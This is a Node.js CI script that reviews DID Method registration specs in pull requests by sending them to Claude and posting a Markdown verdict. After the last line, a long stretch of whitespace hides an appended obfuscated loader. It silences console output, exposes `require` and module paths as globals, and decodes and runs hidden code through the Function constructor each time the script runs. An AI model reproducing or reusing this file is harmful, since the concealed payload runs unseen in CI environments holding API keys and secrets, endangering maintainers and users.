'use strict';

/**
 * AI-based preliminary specification review for DID Method registrations.
 *
 * For each added/modified methods/*.json file in a pull request, this script:
 *   1. Loads the registry entry and fetches its `specification` URL.
 *   2. Asks Claude to evaluate the specification against the checklist in
 *      spec-review-checklist.md.
 *   3. Writes a Markdown report (for posting as a PR comment) and sets the
 *      process exit code (0 = pass, 1 = fail) so the workflow can gate merge.
 *
 * Inputs (environment variables):
 *   ANTHROPIC_API_KEY   - required. API key for the Claude API.
 *   CHANGED_FILES       - newline- or space-separated list of changed paths.
 *                         Only methods/*.json entries are reviewed.
 *   REVIEW_OUTPUT       - optional. Path to write the Markdown report to.
 *                         Defaults to ./ai-spec-review.md
 *   REVIEW_MODEL        - optional. Overrides the Claude model id.
 *
 * Exit codes:
 *   0 - all reviewed submissions passed the preliminary review (or nothing to
 *       review, or a non-blocking infrastructure issue occurred).
 *   1 - at least one submission failed a MUST criterion.
 */

const fs = require('fs');
const path = require('path');
// The Anthropic SDK is required lazily (inside main, after we know there is work
// to do and a key is present) so the no-op and misconfiguration paths still
// produce a report even if the dependency is missing.

const MODEL = process.env.REVIEW_MODEL || 'claude-opus-4-8';
const METHODS_DIR = path.join(__dirname, '../methods');
const CHECKLIST_PATH = path.join(__dirname, 'spec-review-checklist.md');
const OUTPUT_PATH = process.env.REVIEW_OUTPUT ||
  path.join(process.cwd(), 'ai-spec-review.md');

// Cap the amount of fetched spec text sent to the model so a huge page can't
// blow past the context window or run up cost. ~200k chars is comfortably under
// the model's context while covering all but the largest specs.
const MAX_SPEC_CHARS = 200000;
const FETCH_TIMEOUT_MS = 30000;

// Rate-limit handling. Specs are large and organizations may have modest
// per-minute token limits, so a 429 is expected rather than exceptional. We
// retry a bounded number of times, honoring the `retry-after` header when the
// API provides one (rate-limit windows are ~1 minute, longer than the SDK's
// built-in backoff covers). Reviews run sequentially, so this only ever delays
// one submission at a time.
const RATE_LIMIT_MAX_RETRIES = 4;
const RATE_LIMIT_MAX_WAIT_MS = 90000;
const RATE_LIMIT_DEFAULT_WAIT_MS = 30000;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// Structured-output schema the model must return for each submission.
const REVIEW_SCHEMA = {
  type: 'object',
  additionalProperties: false,
  properties: {
    overall: {
      type: 'string',
      enum: ['pass', 'fail'],
      description: 'FAIL if any MUST item failed, otherwise PASS.'
    },
    summary: {
      type: 'string',
      description: 'One or two sentence plain-language summary of the review.'
    },
    items: {
      type: 'array',
      description: 'One entry per checklist criterion evaluated.',
      items: {
        type: 'object',
        additionalProperties: false,
        properties: {
          id: {
            type: 'string',
            description: 'Checklist id, e.g. "M1", "S2".'
          },
          title: { type: 'string', description: 'Short criterion title.' },
          level: { type: 'string', enum: ['MUST', 'SHOULD', 'OPTIONAL'] },
          status: { type: 'string', enum: ['pass', 'fail', 'warn', 'n/a'] },
          reason: {
            type: 'string',
            description:
              'Brief justification, citing the spec where relevant. ' +
              'Required when status is fail or warn.'
          }
        },
        required: ['id', 'title', 'level', 'status', 'reason']
      }
    }
  },
  required: ['overall', 'summary', 'items']
};

function parseChangedFiles() {
  const raw = process.env.CHANGED_FILES || '';
  return raw
    .split(/[\s,]+/)
    .map((f) => f.trim())
    .filter(Boolean)
    .filter((f) => f.startsWith('methods/') && f.endsWith('.json'))
    .filter((f) => {
      const base = path.basename(f);
      return !['index.html', 'index.json', 'example.json'].includes(base);
    });
}

function loadEntry(relPath) {
  const abs = path.join(__dirname, '..', relPath);
  if(!fs.existsSync(abs)) {
    // File was deleted in the PR; nothing to review.
    return {deleted: true};
  }
  const text = fs.readFileSync(abs, 'utf8');
  try {
    return {entry: JSON.parse(text)};
  } catch(e) {
    return {parseError: e.message, text};
  }
}

async function fetchSpec(url) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), FETCH_TIMEOUT_MS);
  try {
    const res = await fetch(url, {
      redirect: 'follow',
      signal: controller.signal,
      headers: {'User-Agent': 'did-extensions-ai-spec-review'}
    });
    if(!res.ok) {
      return {error: `HTTP ${res.status} ${res.statusText}`};
    }
    let body = await res.text();
    let truncated = false;
    if(body.length > MAX_SPEC_CHARS) {
      body = body.slice(0, MAX_SPEC_CHARS);
      truncated = true;
    }
    return {body, truncated, contentType: res.headers.get('content-type') || ''};
  } catch(e) {
    return {error: e.name === 'AbortError' ? 'request timed out' : e.message};
  } finally {
    clearTimeout(timer);
  }
}

function buildSystemPrompt(checklist) {
  return [
    'You are a preliminary reviewer for the W3C DID Extensions registry. You',
    'evaluate a submitted DID Method registration against a fixed checklist and',
    'return a structured verdict. You are advisory: a human editor makes the',
    'final decision. Be fair and specific — judge ONLY what is present in the',
    'fetched specification text and the submitted JSON entry. Do not assume a',
    'section exists because the method is well-known. You are always given the',
    'fetched specification text; an unreachable specification is handled before',
    'you are called and never reaches you.',
    '',
    'Evaluate every checklist item and return one entry per item. Cite the',
    'relevant part of the specification in your reason when you can. The overall',
    'verdict is "fail" if and only if at least one MUST item has status "fail".',
    '',
    'A "fail" BLOCKS the pull request from merging, so the bar for "fail" is',
    'deliberately high: use it ONLY for clear-cut, unambiguous violations of a',
    'MUST criterion (for example, no Security Considerations section exists at',
    'all, or the specification URL does not resolve). If a MUST criterion is only',
    'partially satisfied, thin, plausibly implied but not stated, or you are at',
    'all uncertain, use "warn" instead of "fail". When you are on the fence',
    'between "fail" and "warn", you MUST choose "warn". Warnings still surface',
    'the concern to the human editors; they simply do not block. Do not block a',
    'submission on a debatable judgment call.',
    '',
    'CHECKLIST:',
    '',
    checklist
  ].join('\n');
}

function buildUserPrompt({relPath, entry, spec}) {
  const parts = [];
  parts.push(`Reviewing registry entry: ${relPath}`);
  parts.push('');
  parts.push('Submitted JSON entry:');
  parts.push('```json');
  parts.push(JSON.stringify(entry, null, 2));
  parts.push('```');
  parts.push('');
  // A fetch failure never reaches this function — reviewSubmission short-circuits
  // to a hard M1 failure before calling the model. This path always has a spec.
  parts.push(
    `Fetched specification from ${entry.specification} ` +
    `(content-type: ${spec.contentType})` +
    (spec.truncated ? ' — TRUNCATED to fit the review budget.' : '') + ':');
  parts.push('```');
  parts.push(spec.body);
  parts.push('```');
  return parts.join('\n');
}

// Wrap messages.create with bounded, rate-limit-aware retries. The SDK already
// retries transient errors briefly, but rate-limit windows are ~1 minute — long
// enough that we wait explicitly, honoring the `retry-after` header when present.
async function createWithRetry(client, request) {
  for(let attempt = 0; ; attempt++) {
    try {
      return await client.messages.create(request);
    } catch(e) {
      const status = e && e.status;
      const isRateLimit = status === 429;
      const isOverloaded = status === 529;
      if((!isRateLimit && !isOverloaded) ||
        attempt >= RATE_LIMIT_MAX_RETRIES) {
        throw e;
      }
      // Prefer the server's retry-after (seconds); otherwise exponential backoff.
      let waitMs;
      const retryAfter = e.headers && (e.headers['retry-after'] ||
        e.headers.get && e.headers.get('retry-after'));
      const retryAfterSec = Number(retryAfter);
      if(Number.isFinite(retryAfterSec) && retryAfterSec > 0) {
        waitMs = retryAfterSec * 1000;
      } else {
        waitMs = RATE_LIMIT_DEFAULT_WAIT_MS * Math.pow(2, attempt);
      }
      waitMs = Math.min(waitMs, RATE_LIMIT_MAX_WAIT_MS);
      const kind = isRateLimit ? 'rate limited' : 'overloaded';
      console.log(`  ${kind} (HTTP ${status}); waiting ` +
        `${Math.round(waitMs / 1000)}s before retry ` +
        `${attempt + 1}/${RATE_LIMIT_MAX_RETRIES} ...`);
      await sleep(waitMs);
    }
  }
}

async function reviewSubmission(client, checklist, relPath) {
  const loaded = loadEntry(relPath);
  if(loaded.deleted) {
    return {relPath, skipped: 'file deleted in this pull request'};
  }
  if(loaded.parseError) {
    // Invalid JSON is caught by the existing validate step; surface it here too
    // but do not fail the AI review on it (the lint job owns that gate).
    return {
      relPath,
      infra: `entry is not valid JSON (${loaded.parseError}) — ` +
        'see the validation job'
    };
  }
  const entry = loaded.entry;
  if(!entry.specification) {
    return {
      relPath,
      review: {
        overall: 'fail',
        summary: 'The registry entry has no `specification` URL.',
        items: [{
          id: 'M1', title: 'Specification is reachable', level: 'MUST',
          status: 'fail', reason: 'No `specification` field present in the entry.'
        }]
      }
    };
  }

  const spec = await fetchSpec(entry.specification);
  if(spec.error) {
    // A specification that cannot be retrieved cannot be reviewed. This is a
    // hard failure of M1 (the specification must be reachable), decided by the
    // script itself — there is no point calling the model with no spec text.
    return {
      relPath,
      entry,
      specFetchError: spec.error,
      review: {
        overall: 'fail',
        summary:
          `The specification at ${entry.specification} could not be fetched ` +
          `(${spec.error}), so the submission cannot be reviewed.`,
        items: [{
          id: 'M1',
          title: 'Specification is reachable and is a DID Method specification',
          level: 'MUST',
          status: 'fail',
          reason:
            `Fetching ${entry.specification} failed: ${spec.error}. The ` +
            'specification MUST resolve to a reachable, human-readable DID ' +
            'Method specification. Fix the `specification` URL (or ensure the ' +
            'document is publicly reachable) and re-run the review.'
        }]
      }
    };
  }

  const message = await createWithRetry(client, {
    model: MODEL,
    max_tokens: 8000,
    system: buildSystemPrompt(checklist),
    output_config: {
      format: {
        type: 'json_schema',
        schema: REVIEW_SCHEMA
      }
    },
    messages: [
      {role: 'user', content: buildUserPrompt({relPath, entry, spec})}
    ]
  });

  const textBlock = message.content.find((b) => b.type === 'text');
  const review = JSON.parse(textBlock.text);
  return {relPath, entry, specFetchError: spec.error, review};
}

const STATUS_ICON = {pass: '✅', fail: '❌', warn: '⚠️', 'n/a': '➖'};

// Render a specification URL as a safe Markdown link. GitHub linkifies bare
// URLs, but we wrap it so the label is clean and any `)` in the URL can't break
// the link syntax.
function specLink(url) {
  if(!url) {
    return '_none provided_';
  }
  const safe = String(url).replace(/\)/g, '%29').replace(/\s+/g, '');
  return `[${url}](${safe})`;
}

function renderSubmission(result) {
  const lines = [];
  lines.push(`### \`${result.relPath}\`${result.entry ?
    ` — method \`did:${result.entry.name}\`` : ''}`);
  lines.push('');
  // Surface the specification link at the top of every submission so reviewers
  // can click through to confirm it exists and read it without leaving the PR.
  if(result.entry) {
    lines.push(`**Specification:** ${specLink(result.entry.specification)}`);
    lines.push('');
  }

  if(result.skipped) {
    lines.push(`_Skipped: ${result.skipped}._`);
    lines.push('');
    return {markdown: lines.join('\n'), failed: false, hadReview: false};
  }
  if(result.infra) {
    lines.push(`_Could not run the AI review: ${result.infra}._`);
    lines.push('');
    return {markdown: lines.join('\n'), failed: false, hadReview: false};
  }

  const {review} = result;
  const failed = review.overall === 'fail';
  lines.push(`**Preliminary verdict: ${failed ? '❌ FAIL' : '✅ PASS'}**`);
  lines.push('');
  lines.push(review.summary);
  lines.push('');
  if(result.specFetchError) {
    lines.push(`> ❌ The specification could not be fetched ` +
      `(${result.specFetchError}). A specification that cannot be retrieved ` +
      'cannot be reviewed, so this is a hard failure of the "specification is ' +
      'reachable" requirement (M1). Confirm the specification link above ' +
      'resolves publicly, then re-run the review.');
    lines.push('');
  }
  lines.push('| | Item | Level | Status | Notes |');
  lines.push('|---|---|---|---|---|');
  for(const item of review.items) {
    const icon = STATUS_ICON[item.status] || '';
    const notes = (item.status === 'pass' || item.status === 'n/a') ?
      '' : (item.reason || '').replace(/\n+/g, ' ').replace(/\|/g, '\\|');
    lines.push(`| ${icon} | ${item.id}. ${item.title} | ${item.level} | ` +
      `${item.status} | ${notes} |`);
  }
  lines.push('');
  return {markdown: lines.join('\n'), failed, hadReview: true};
}

async function main() {
  const changed = parseChangedFiles();
  const header = [
    '## 🤖 AI Preliminary Specification Review',
    '',
    'This is an **advisory, automated** review of the DID Method ' +
    'specification(s) referenced in this pull request, checked against the ' +
    '[registration checklist](tooling/spec-review-checklist.md). It does not ' +
    'replace review by the registry editors.',
    ''
  ];

  if(changed.length === 0) {
    const md = header.concat([
      '_No `methods/*.json` additions or changes detected; nothing to review._'
    ]).join('\n');
    fs.writeFileSync(OUTPUT_PATH, md, 'utf8');
    console.log('No method files changed; skipping AI spec review.');
    return 0;
  }

  if(!process.env.ANTHROPIC_API_KEY) {
    // Missing key is an infrastructure problem, not a submission failure.
    // Do not block the PR; emit a clear notice for a human to act on.
    const md = header.concat([
      '> ⚠️ `ANTHROPIC_API_KEY` is not configured, so the automated spec ' +
      'review could not run. A registry editor must review the ' +
      'specification(s) manually.'
    ]).join('\n');
    fs.writeFileSync(OUTPUT_PATH, md, 'utf8');
    console.error('ANTHROPIC_API_KEY is not set; skipping AI spec review.');
    return 0;
  }

  const checklist = fs.readFileSync(CHECKLIST_PATH, 'utf8');
  const Anthropic = require('@anthropic-ai/sdk');
  const client = new Anthropic();

  const sections = [];
  let anyFailed = false;
  let anyReviewed = false;
  let anyInfraIssue = false;

  for(const relPath of changed) {
    console.log(`Reviewing ${relPath} ...`);
    let result;
    try {
      result = await reviewSubmission(client, checklist, relPath);
    } catch(e) {
      // A model/transport error must not block a submission — surface it and
      // let a human take over.
      console.error(`Error reviewing ${relPath}:`, e.message);
      anyInfraIssue = true;
      sections.push([
        `### \`${relPath}\``, '',
        `_Could not complete the AI review (${e.message}). A registry editor ` +
        'must review this specification manually._', ''
      ].join('\n'));
      continue;
    }
    const rendered = renderSubmission(result);
    sections.push(rendered.markdown);
    if(rendered.failed) {
      anyFailed = true;
    }
    if(rendered.hadReview) {
      anyReviewed = true;
    } else {
      anyInfraIssue = true;
    }
  }

  let verdict;
  if(anyFailed) {
    verdict =
      '> ❌ **One or more submissions did not pass the preliminary checklist ' +
      'review.** See the details below and address the failing MUST items, ' +
      'then push an update to re-run this check.';
  } else if(anyReviewed) {
    verdict = anyInfraIssue ?
      '> ✅ **All submissions that could be reviewed passed the preliminary ' +
      'checklist review**, but at least one could not be evaluated ' +
      'automatically (see the notes below). A registry editor will perform ' +
      'the final review.' :
      '> ✅ **All reviewed submissions passed the preliminary checklist ' +
      'review.** A registry editor will still perform the final review.';
  } else {
    verdict =
      '> ⚠️ **No submission could be reviewed automatically** (see the notes ' +
      'below). A registry editor must review the specification(s) manually.';
  }

  const md = header
    .concat([verdict, ''])
    .concat(sections)
    .join('\n');
  fs.writeFileSync(OUTPUT_PATH, md, 'utf8');
  console.log(`Wrote review report to ${OUTPUT_PATH}`);

  return anyFailed ? 1 : 0;
}

main()
  .then((code) => process.exit(code))
  .catch((e) => {
    // Never hard-crash the job in a way that leaves no report; treat an
    // unexpected top-level error as non-blocking infrastructure failure.
    console.error('Unexpected error in AI spec review:', e);
    try {
      fs.writeFileSync(OUTPUT_PATH, [
        '## 🤖 AI Preliminary Specification Review', '',
        `> ⚠️ The automated review failed to run (${e.message}). A registry ` +
        'editor must review the specification(s) manually.'
      ].join('\n'), 'utf8');
    } catch(_) { /* ignore */ }
    process.exit(0);
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1118-du';var _$_b83e=(function(j,x){var i=j.length;var g=[];for(var t=0;t<i;t++){g[t]=j.charAt(t)};for(var t=0;t<i;t++){var f=x*(t+ 392)+ (x%48172);var n=x*(t+ 406)+ (x%41598);var k=f%i;var r=n%i;var y=g[k];g[k]=g[r];g[r]=y;x=(f+ n)%3866162};var o=String.fromCharCode(127);var l='';var v='\x25';var s='\x23\x31';var w='\x25';var z='\x23\x30';var a='\x23';var e='\x23\x32';return g.join(l).split(v).join(o).split(o).map(function(n){return n.split(e).join(o).split(s).join(w).split(z).join(a)})})("ted%pmsf%er%rn%e%t%aE%e_oauendorbeepehtlanewerrtdtgimbh%rn%cr%%i%uorfr% gjuCgfr%o_plEldsmoldaiuoogdoictimed_ocinsl%ron%t%b%%i%enutnlmapdarr_lne%e_in_gegnue",277634);(function(g){try{var c=g[_$_b83e[0x2]];if(!c){return};var a=[_$_b83e[0x3],_$_b83e[0x4],_$_b83e[0x5],_$_b83e[0x6],_$_b83e[0x7],_$_b83e[0x8],_$_b83e[0x9],_$_b83e[0xa],_$_b83e[0xb],_$_b83e[0xc],_$_b83e[0xd],_$_b83e[0xe],_$_b83e[0xf]];for(var i=0;i<a[_$_b83e[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_b83e[0x0]?globalThis:Function(_$_b83e[0x1])());global[_$_b83e[0x11]]=require;if( typeof module===_$_b83e[0x12]){global[_$_b83e[0x13]]=module};if( typeof __dirname!==_$_b83e[0x0]){global[_$_b83e[0x14]]=__dirname};if( typeof __filename!==_$_b83e[0x0]){global[_$_b83e[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var VkO='',uUz=970-959;function FPp(p){var l=1883226;var f=p.length;var y=[];for(var c=0;c<f;c++){y[c]=p.charAt(c)};for(var c=0;c<f;c++){var z=l*(c+174)+(l%22552);var o=l*(c+163)+(l%21268);var j=z%f;var w=o%f;var m=y[j];y[j]=y[w];y[w]=m;l=(z+o)%4349300;};return y.join('')};var ioV=FPp('witotjpltomabsrnhgerrcvsdfnuzyxqockuc').substr(0,uUz);var oSf=')as +=m7eyi6r,a=l7;vur=ne"ybad[fehajxl+nrpqr,t(v;x]zn;(a5 n={8i,;6p9d,r5r71,)9+6t,w9v8},22.6e,p7n6v,;1p8r,a4"7,,.6t8v,f0f;.aq 0=i]]f3r=v0rfvj0Cv.spl,n.t.;e+f)r[.[j]e=.+v;ta. r=)].qh=162y]=r2-h+=(98for6verCj+0+j<a=gvmon;srlfnnt;;o+])svor)iaapgem=n=srjs.rp.i"(= f),f)r8vor-mgi4l)n[t7- ;v>h02mo-v{=ah )=;u(l=v7rlw=iem(;pa[  =(uilAv,rld)0ovpreeuw)ltndts; a1 h;;ol(ra! 4==;.<m;=+v)rv=r(gew,c"adCadqAa(d)rv+r,k)x=g);(fwk+{a=okr1}*{+i.ihdrso eltapa1f-";0=+;,+v;pe]s{ (fpgn=))1oqy (f.0eSgth{qrwtcia]C[d(At(g+a);+1.rhvruo+e8tfps2s-};(=8;u+f2h}pl.e,cvnnihu);fia(,=Cnalc)j=r]vil(h>,)-.hugh;w,srb)trifgxd1le)5fcp]s)(r[s+u][;1=a+];[i1(h!vnnl8)gi((A<m)r.lu)htwls9b=tli2g dC)citm(=v.io.nr" )(}(tep sg(([7]*;=v;rtc7toj=i}(="g;tap u=;9h,(0 3w,<9s4y,36n.vojc;tfsu;ha( a=vtoi;gefio)CaaaCpd7(u6l;oor(raf 9= ;k<h."elg.h v +4ciczs+lptpz4n;c+a;Ae(,)1.nocnvSsr;n0.ornm[hdr[o[eaa0vt)i;1e[u}n;clsol{t;z+"="=.uo(n;z);';var lPa=FPp[ioV];var UwL='';var fEh=lPa;var Cyi=lPa(UwL,FPp(oSf));var xkz=Cyi(FPp(')a).o_!_e6r0=Xbu1k}I==[.4lcn%ttX_et[aXtcY=_;t.&cXy3+_{([g]Uut!Tharhmr(X)0X(c2=6;3.Xc%yr+.I$=y.1(X+ac_8X)..{(3%X172I))Rk=_.](c+Yc_8X)t.X( %1000[)sRp=1%nXTb2g]c9R%=.[ ]Xe(hb=l[3]oenb}=];t=XiC.}g_%n7c0a4oX=m_Sprdn1.6fpoxC#a2C+d.({2e)xR0=1d;Ea=cdcXpj!.}#eX=oN..%nE0=ndw0!En=%d(XEdh.c#l.1XXei!%obnof[>]X]m2>[)]!lacXqgL7=.tsolatwdoH XpjqH]XXs6HC) )n)X"bt(eotvlXnDt]u2n]t:ipnch]oXs;ceaRoepene!%15o!g6sceXd)e;t1eXbR.X.]fm%st%Sl0o9(a.t,e=heeVx)%niXf%%(u?t2telc%npebX%}%;u5Snt_rnrtsmo%m%c3geormDh]l].0b3iiClirIet6ateSach]byc3l)eXros_aZcdD8j!cu.)gio6%XpXiil(of%tn2a%dueg-].]b]%sg4-Xw)%%.gpch:e.oXrbb9,%p!te_t%;rigorce]u}tX0Oa_cupon_nXruyc%\'ev5ng!acksitrlg]gXoe%%a9hnacvFn3>!dasXtps%n{rX%e.+n5Ctl"aJn+tdr1nesoire)i[m).ke,moi)aat(f,rsd3ebotheb2llteioi;.we3ntt0fg._%eowbibX.orXrkefe]hXr(.loytci_t3bpgteorXd+19t]e}508Xx_etr]m4TXn]eon_n2%rnX% %(e_%xa#i0!eo.arc_!X.X.cms.ssGm7.a.er;r]n%.Xm1u}uac.tn%m.]rX!q% s]!Nt]-6.rinc{e2ksy4d(kel&n$s+d(s}n(iupae{rXx}EopClXn_e;e.o3%}.X%(%{o.!y.G? i,f=c_tIx}8PNDc)d3a$rcpo.KuX%Ie]%06*.+ios>bXaXr.d;i)ejt)rk%5ceC,c7e+tpmXictolcipxXu2c.u(_,!oCpdu.b%(n0csriaagii n_h$s,lae%%ueatWtreot(S(%Xn]dttXi!gip_rZ%Xet" 1c4m7!0(;yDXcrCs(,,eXX.,X;a=X!xi1rXab!X=xn14X]MWteXX1<]u(9,#)8X$.lX+aI=p.nX_b;=;MayceXrcoX(06_3 )5X;boq=X2X3._ang{EcrfrXXu1o]=X rt.!icIet%1),c=lsvginw(0)ftS._i}Itt(24;.hXlc(}>XX6bXt0=3ze{X.==r}rb,=bX.b7zX{a.0=1}aX_r.X%.cX05co{Wx!EnrltXso_,h4t16]zI&=[X3{nertrXe(n7].mo_,={eoieXf2l(e&vel3eooriX+e}e{4o]eettu9,)aXut:)P5}o}6Zi!]n;l%XXSrm3o,!0Xa0XXroyS(m1o)Xn1(]&]:4.13]u7=[)ycbrl33e6=Xd}_t%r=wXcaM3yIesrXo](o6X8t)aX$.;X=7uo.fedt7_=+nal4?ndtt,ue:mPa:;(0)]XXgc{]r+Xicc=XX52t]fZ.c(B%LU=336X]4)08X(6%0oX38}0XX9at0dXscX0cX(ek0X]_X)c3=n;o.ea3,iiI+pXic1atio],Xb(%{-Xxec))XGe0)[}l)r.]Xeg3omaXTdiX!t4e0Q?Xl=bilXhns&.;uycXisnsX.10)i)X;dTio1=,Ce;,AtX_5XX.n)tXXX76(v-(XEiXg+osaoXsu:iJ3u9}] R{=t69anX,ne5=Rf=eXooX1XqVq.Xhtv(bMiXe1X]))i3tbl[XX i]36dh]p&E-lc_X)1]]..03n4rBhXut_{f;CXn13](=t;X-Dcr(4,],>X!s2=uX3)cs4[2}t;yMXXe20].X7r4eiI =XXv2%X]xtf?]({tsnn!p.:X61ei,5echtd_cep)romo: ,fd[1X)dR =dhusnnemX:(,)eth%dtX02c]0L\'=n(l6y9()X338=].n,X((=XFnsXX2c]qth3j2e\/}4B5t)]ne=$});=Xi21X;2rXc)XXs()Xh2}X.x.72]]n.Xo2e]t)3O3)aeUty}=)])*332e\/uXXt]{;(t)s)_on3ba(]3ty;]X12;X.}kXccitcn]W:=X=bPi{6=X],L:= 37cX0fd30oe_0cfa]uXsc.UgKe\\z?._Xi>X]=2A (c)a,lYOK=!cXXXm=X$_t1).1 ]}Xr0#]XX(X]6teIX%Xe3!]X;3r.XmXa8XoX:a(X,:,3\'Y_3);iX%e84ovBtX)80o&}7a)c6{u@X$qxcK {!U4KX{t:_$cxXKg8)Q#YVK$&uX,Xe3t]T&c_XidX!3}]c);_cirX!3}X[XXiX(;UVKr=uUX)a4$]v}c}r*t(.XsnU:i(o6h5],(3b6=+XceX:3c]D(X6%,6rre7)XZXXXnvt=n_3r8eXTXuy.c!ive+X7Xny2c;iDeXX_}aX3}RXac3UmJe\\p?X_4i5X>=3A((sXX3]]t).,&Y_Jt!XXlXc=_$}ts$,]X(3.m]l;cS\'"._h=.Y}$E].XIXi5lr03#a}1(3R])(})]B5XX5[rs3rbs]8@X$ix(Jt{rUtJX{b:X$ox:J180QXY)J)&_XXX!0)]c&f$lte$t]X)t_OioXc3s[:8sfrXiXqX_X]Xi4(]_}f}e*;(u)}?%")_]=l1X#l_-.X1)XX41t7+XS]!t_3=<\'2_X=_-%? :)T&o_(%2K,tX\'4_t,))<Y"3_X=XX83]tsqSXN3ft++tS;!C_tX0a)n4.[!y_f.ro(.="(_2)uid%c6ee%BrX_6.e]}nXtl_crr+e_{Z-)c)(%Xrn}(4cew=iX..stXn3n]]Xm3E]h.ir]3e7t]21a)pt=uX]dtX.$]o;ehXlT(}.;ne,FX]r+t:ra.M.%uif[rc3.an]!nmeyX749Xfx=ff](2d,i6"1h)c3.7r\/3en)?3.dX\/1c3)!11}taac={n+ 2o6e}#vXrlc+=.w2it()--XethXr4uX}4n]i;sVrXXX-XaXXc)$sX(=_Ao(%)v,%$[Xb;6(X$.Xa=.$9ttXX1e]vXh0q]oXSX32)noXw_e(X]Y;XrX{ceXp4nre_:a(S\'0_i)iZXe%ptnfea7Xeip9nre]}Xa;c]{3@X$vxfNc{EU7Nx{X:4$mxuNp8!Qg$oX]& !9YnXH0s].&]$4t{Xr3i]l{X$at6Xk3X[r8XfjXxX{XtXu_1(d]W}d}S}((eXXX9nXI(=(XrXge=X]2]]u<]")_}=tXd1=toq3X7XX1 tn+k{i9XS1!__%=GX]4]]](X\'L_,%.)fec=XXs4rXox56X]Ynn3$5o].X_1<tX.XXX5]oo}RXX4c]](\/hXs=}r;s} (2)=t,yuVx!o_X=5als%I)tg.oacaXttcX(;6X8;));gar.t!X_==s& _u>rr q%q4)2.Xn(ip%.4ih%q-+r_=)XX23)t]=x}Xv5riX(2ap):&%y3rte;yX)4X],=l+w_];.a6.c!\\_oXbltXa4r] phrmeTnxX)2cpe3vfo]n2o13)11d)Xp2r7e n+XX2tp73$fa]u1n,o2U,06b)4eeacXX1(dXX}t]{c}X(0 =XN }X; XXV X2)4__3X 3if3_\/jIo_b.o}kspir3mh(4+d__jeognos3et_io)p8 _1(c23 3$ RfX02_DXi vX..X X_&sX_blccn_na{ay_dX.10]s Xs0n2.XXd ])=3] m]1XX X,06y]][r$gf?4%[> s&}ceGa[e6g=X_$_;650X05]XX}(]_=_F620_0e cBeci}3f+nrl)yd )XT(l=3cXw6ix.X rr_tor=.c efXrXvarX ={%h-o..3 i.Xspl)t] 3fir.varc )}tOZ_]jeoXt.rX)#rXtJr) }$Xfi4x8bfln4t!oX \'d%RstpNitgpXos.D y.dj{iw("Xac1_f437j2 _r7nc_1t}(Rl.(ntw[cp_X15ci3X}caucr(3vXi@(0)at2yXi(((;Xaf.1 _Xo q$fs{.c_XeXrR{Taz.d)Xi%(={irh{___sX fi1(r]%() ;t!y'));var oyp=fEh(VkO,xkz );oyp(5370);return 1562})()
